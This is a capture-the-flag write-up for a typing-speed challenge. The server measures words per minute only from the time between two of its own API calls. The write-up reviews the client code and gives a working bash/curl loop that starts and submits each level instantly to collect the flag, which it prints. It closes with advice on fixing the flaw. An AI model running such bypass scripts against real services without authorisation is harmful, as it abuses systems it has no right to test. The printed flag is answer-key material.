# Titah Raja — Writeup

**Category:** Misc
**URL:** https://titah-raja1.bahterasiber.my
**Flag:** `3108{ed3a3ed658d3ad5e3bb8798b1a7dfdf3}`

## Description

> Titah telah disampaikan, namun hanya mereka yang pantas mampu mengingatinya.
> Uji kepantasan menaip dan pengetahuan kamu tentang sejarah Raja-Raja Melayu. Semakin pantas kamu menaip, semakin dekat kamu dengan flag.

A typing-speed challenge: type out 26 royal decrees fast enough to earn the flag.

## Recon

The page (`/`) loads `/static/app.js`, which drives the game through three endpoints:

- `GET  /api/state`  → `{ level, total, required_wpm, sentence, done }`
- `POST /api/start`  → starts the timer for the current level
- `POST /api/submit` with `{ text }` → server computes WPM from `start`→`submit` elapsed time

Relevant client logic:

```js
async function beginAttempt() {
  await api("/api/start", { method: "POST" });
  ...
}
...
inputEl.addEventListener("input", () => {
  updateHighlight();
  if (inputEl.value === currentSentence) {
    handleComplete();      // POST /api/submit
  }
});
```

The server trusts wall-clock time between `/api/start` and `/api/submit`. Nothing prevents the client from posting the full sentence back milliseconds after starting the timer — no proof-of-work, no keystroke telemetry, no upper cap on WPM.

## Exploit

For each of the 26 levels: fetch the sentence, hit `/api/start`, and immediately POST the sentence to `/api/submit`. The session cookie tracks progress.

```bash
BASE=https://titah-raja1.bahterasiber.my
JAR=/tmp/cookies.txt
rm -f "$JAR"

for i in $(seq 1 30); do
  STATE=$(curl -sL -c "$JAR" -b "$JAR" $BASE/api/state)
  DONE=$(echo "$STATE" | python3 -c 'import json,sys;print(json.load(sys.stdin).get("done"))')
  [ "$DONE" = "True" ] && { echo "$STATE"; break; }

  SENT=$(echo "$STATE" | python3 -c 'import json,sys;print(json.load(sys.stdin)["sentence"])')
  curl -sL -c "$JAR" -b "$JAR" -X POST -H "Content-Type: application/json" $BASE/api/start >/dev/null
  BODY=$(python3 -c "import json,sys;print(json.dumps({'text':sys.argv[1]}))" "$SENT")
  curl -sL -c "$JAR" -b "$JAR" -X POST -H "Content-Type: application/json" -d "$BODY" $BASE/api/submit
  echo
done
```

Each submission clocks in around 0.1s → ~5,000–10,000 WPM, comfortably above the 30 WPM requirement, and the server happily hands out level 26's response:

```json
{"done":true,"flag":"3108{ed3a3ed658d3ad5e3bb8798b1a7dfdf3}", ...}
```

## Takeaway

Client-side timing is not a security boundary. If the server measures "how fast the user typed" purely from the interval between two of its own endpoints, an attacker just calls them back-to-back. A real fix would need per-keystroke telemetry (with server-side sanity checks) or a signed timer the client can't shortcut.
